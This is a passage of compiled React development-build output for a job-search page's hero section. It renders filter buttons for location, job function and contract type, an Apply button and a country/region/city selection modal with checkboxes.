                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "flex items-center gap-2 font-[lvr]",
                                                            children: [
                                                                selectedCountries.length + selectedRegions.length + selectedCities.length > 0 && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-xs text-gray-900",
                                                                    children: selectedCountries.length + selectedRegions.length + selectedCities.length
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 481,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    width: "20",
                                                                    height: "20",
                                                                    viewBox: "0 0 24 24",
                                                                    "aria-hidden": "true",
                                                                    role: "img",
                                                                    xmlns: "http://www.w3.org/2000/svg",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M9 6l6 6-6 6",
                                                                        fill: "none",
                                                                        stroke: "currentColor",
                                                                        strokeWidth: "2",
                                                                        strokeLinecap: "round",
                                                                        strokeLinejoin: "round"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 485,
                                                                        columnNumber: 17
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 484,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 479,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 473,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    type: "button",
                                                    onClick: ()=>setShowJobModal(true),
                                                    "aria-label": "Select a job function type",
                                                    className: "flex items-center justify-between px-6 py-3 text-sm font-light hover:bg-gray-50 transition-colors border border-gray-200 rounded-full",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                            className: "text-gray-900 font-[lvr]",
                                                            children: "Job functions"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 495,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "flex items-center gap-2 font-[lvr]",
                                                            children: [
                                                                selectedJobs.length > 0 && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-xs text-gray-900",
                                                                    children: selectedJobs.length
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 498,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    width: "20",
                                                                    height: "20",
                                                                    viewBox: "0 0 24 24",
                                                                    "aria-hidden": "true",
                                                                    role: "img",
                                                                    xmlns: "http://www.w3.org/2000/svg",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M9 6l6 6-6 6",
                                                                        fill: "none",
                                                                        stroke: "currentColor",
                                                                        strokeWidth: "2",
                                                                        strokeLinecap: "round",
                                                                        strokeLinejoin: "round"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 501,
                                                                        columnNumber: 17
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 500,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 496,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 490,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    type: "button",
                                                    onClick: ()=>setShowContractModal(true),
                                                    "aria-label": "Select a contract type",
                                                    className: "flex items-center justify-between px-6 py-3 text-sm font-light hover:bg-gray-50 transition-colors border border-gray-200 rounded-full",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                            className: "text-gray-900 font-[lvr]",
                                                            children: "Contract type"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 511,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "flex items-center gap-2 font-[lvr]",
                                                            children: [
                                                                selectedContracts.length > 0 && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-xs text-gray-900",
                                                                    children: selectedContracts.length
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 514,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    width: "20",
                                                                    height: "20",
                                                                    viewBox: "0 0 24 24",
                                                                    "aria-hidden": "true",
                                                                    role: "img",
                                                                    xmlns: "http://www.w3.org/2000/svg",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M9 6l6 6-6 6",
                                                                        fill: "none",
                                                                        stroke: "currentColor",
                                                                        strokeWidth: "2",
                                                                        strokeLinecap: "round",
                                                                        strokeLinejoin: "round"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 518,
                                                                        columnNumber: 17
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 517,
                                                                    columnNumber: 15
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 512,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 506,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                    className: "flex gap-3",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                            onClick: handleApplyClick,
                                                            className: "flex-1 px-6 py-3 bg-black text-white rounded-full text-sm font-light hover:bg-gray-800 transition-colors",
                                                            children: "Apply"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 524,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                            "aria-label": "Set an alert",
                                                            type: "button",
                                                            className: "flex items-center justify-center hover:bg-gray-50 transition-colors border border-black rounded-full w-12 h-12 shrink-0",
                                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                version: "1.1",
                                                                "aria-hidden": "true",
                                                                focusable: "false",
                                                                xmlns: "http://www.w3.org/2000/svg",
                                                                xmlnsXlink: "http://www.w3.org/1999/xlink",
                                                                fill: "none",
                                                                viewBox: "-.03 -.03 13.57 16.05",
                                                                className: "w-4 h-4",
                                                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    fill: "currentColor",
                                                                    d: "M8.692 14.112c-.101 1.138-.823 1.848-1.87 1.887-1.049.038-1.829-.67-2.03-1.887zM6.084.244c.733-.528 1.66-.162 1.763.74.028.497.028.996 0 1.493a3 3 0 0 0 .403.19c2.144.624 3.435 2.067 3.915 4.208.21.93.232 1.902.338 2.855.068.602.133 1.195.205 1.871.519.316 1.064 1.181.652 1.79-.239.343-.753.376-1.165.377H1.572a4.535 4.535 0 0 1-.606-.035C.024 13.6-.292 12.812.3 12.045c.158-.176.328-.34.51-.493.152-1.434.279-2.892.475-4.341a5.43 5.43 0 0 1 3.73-4.483c.18-.066.379-.12.631-.196v-1.37c-.018-.36.147-.705.437-.918z"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 532,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                lineNumber: 531,
                                                                columnNumber: 15
                                                            }, ("TURBOPACK compile-time value", void 0))
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 530,
                                                            columnNumber: 13
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 523,
                                                    columnNumber: 11
                                                }, ("TURBOPACK compile-time value", void 0))
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                            lineNumber: 453,
                                            columnNumber: 9
                                        }, ("TURBOPACK compile-time value", void 0))
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                    lineNumber: 356,
                                    columnNumber: 7
                                }, ("TURBOPACK compile-time value", void 0))
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                lineNumber: 355,
                                columnNumber: 5
                            }, ("TURBOPACK compile-time value", void 0)),
                            showCountryModal && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "fixed inset-0 bg-black/60 flex items-start justify-end",
                                onClick: ()=>setShowCountryModal(false),
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                    className: "bg-white w-full lg:max-w-[50vw] max-w-full h-screen overflow-hidden flex flex-col animate-slide-in-right lg:px-36 max-lg:px-0",
                                    onClick: (e)=>e.stopPropagation(),
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                            className: "px-6 py-5 flex items-center justify-between mt-16",
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                    className: "flex items-center gap-3",
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                            onClick: ()=>setShowCountryModal(false),
                                                            className: "text-gray-900 hover:text-gray-600 ",
                                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                className: "w-5 h-5",
                                                                fill: "none",
                                                                stroke: "currentColor",
                                                                viewBox: "0 0 24 24",
                                                                strokeWidth: "2",
                                                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                    strokeLinecap: "round",
                                                                    strokeLinejoin: "round",
                                                                    d: "M15 19l-7-7 7-7"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 548,
                                                                    columnNumber: 19
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            }, void 0, false, {
                                                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                lineNumber: 547,
                                                                columnNumber: 17
                                                            }, ("TURBOPACK compile-time value", void 0))
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 546,
                                                            columnNumber: 15
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("h3", {
                                                            className: "text-base font-normal text-gray-900",
                                                            children: "Country/Region/City"
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 551,
                                                            columnNumber: 15
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 545,
                                                    columnNumber: 13
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                    onClick: ()=>{
                                                        setSelectedCountries([]);
                                                        setSelectedRegions([]);
                                                        setSelectedCities([]);
                                                    },
                                                    className: "text-sm text-gray-600 hover:text-gray-900 underline",
                                                    children: "Clear All Filters"
                                                }, void 0, false, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 553,
                                                    columnNumber: 13
                                                }, ("TURBOPACK compile-time value", void 0))
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                            lineNumber: 544,
                                            columnNumber: 11
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                            className: "p-6 space-y-4 overflow-y-auto flex-1",
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                            onClick: ()=>setExpandedSection(expandedSection === "country" ? "" : "country"),
                                                            className: "w-full text-left py-2 px-4 hover:bg-gray-50 flex items-center justify-between border-b border-gray-100",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-sm font-light",
                                                                    children: "Country/region"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 569,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    className: `w-4 h-4 text-gray-400 transition-transform ${expandedSection === "country" ? "rotate-180" : ""}`,
                                                                    fill: "currentColor",
                                                                    viewBox: "0 0 24 24",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M19 9l-7 7-7-7"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 571,
                                                                        columnNumber: 19
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 570,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 566,
                                                            columnNumber: 15
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        expandedSection === "country" && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "mt-2 space-y-1",
                                                            children: countries.map((country, index)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                                    className: "flex items-center py-2 px-0 hover:bg-gray-50 cursor-pointer rounded",
                                                                    children: [
                                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
                                                                            type: "checkbox",
                                                                            className: "w-4 h-4 border-gray-300 rounded",
                                                                            checked: selectedCountries.includes(country.name),
                                                                            onChange: (e)=>{
                                                                                if (e.target.checked) {
                                                                                    setSelectedCountries([
                                                                                        ...selectedCountries,
                                                                                        country.name
                                                                                    ]);
                                                                                } else {
                                                                                    setSelectedCountries(selectedCountries.filter((c)=>c !== country.name));
                                                                                }
                                                                            }
                                                                        }, void 0, false, {
                                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                            lineNumber: 579,
                                                                            columnNumber: 23
                                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                            className: "ml-3 text-sm font-normal text-gray-900 pr-2 font-[lvl]",
                                                                            children: country.name
                                                                        }, void 0, false, {
                                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                            lineNumber: 591,
                                                                            columnNumber: 23
                                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                            className: "text-sm text-gray-500 font-[lvl]",
                                                                            children: [
                                                                                "(",
                                                                                country.count,
                                                                                ")"
                                                                            ]
                                                                        }, void 0, true, {
                                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                            lineNumber: 592,
                                                                            columnNumber: 23
                                                                        }, ("TURBOPACK compile-time value", void 0))
                                                                    ]
                                                                }, index, true, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 578,
                                                                    columnNumber: 21
                                                                }, ("TURBOPACK compile-time value", void 0)))
                                                        }, void 0, false, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 576,
                                                            columnNumber: 17
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    ]
                                                }, void 0, true, {
                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                    lineNumber: 565,
                                                    columnNumber: 13
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                    children: [
                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                                                            onClick: ()=>setExpandedSection(expandedSection === "region" ? "" : "region"),
                                                            className: "w-full text-left py-2 px-4 hover:bg-gray-50 flex items-center justify-between border-b border-gray-100",
                                                            children: [
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                                                    className: "text-sm font-light",
                                                                    children: "Region/State"
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 603,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0)),
                                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                                                    className: `w-4 h-4 text-gray-400 transition-transform ${expandedSection === "region" ? "rotate-180" : ""}`,
                                                                    fill: "currentColor",
                                                                    viewBox: "0 0 24 24",
                                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                                                        d: "M19 9l-7 7-7-7"
                                                                    }, void 0, false, {
                                                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                        lineNumber: 605,
                                                                        columnNumber: 19
                                                                    }, ("TURBOPACK compile-time value", void 0))
                                                                }, void 0, false, {
                                                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                                    lineNumber: 604,
                                                                    columnNumber: 17
                                                                }, ("TURBOPACK compile-time value", void 0))
                                                            ]
                                                        }, void 0, true, {
                                                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/HeroSection.js",
                                                            lineNumber: 600,
                                                            columnNumber: 15
                                                        }, ("TURBOPACK compile-time value", void 0)),
                                                        expandedSection === "region" && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                                            className: "mt-2 space-y-1",
                                                            children: regions.map((region, index)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                                                    className: "flex items-center py-2 px-0 hover:bg-gray-50 cursor-pointer rounded",
                                                                    children: [
                                                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("input", {
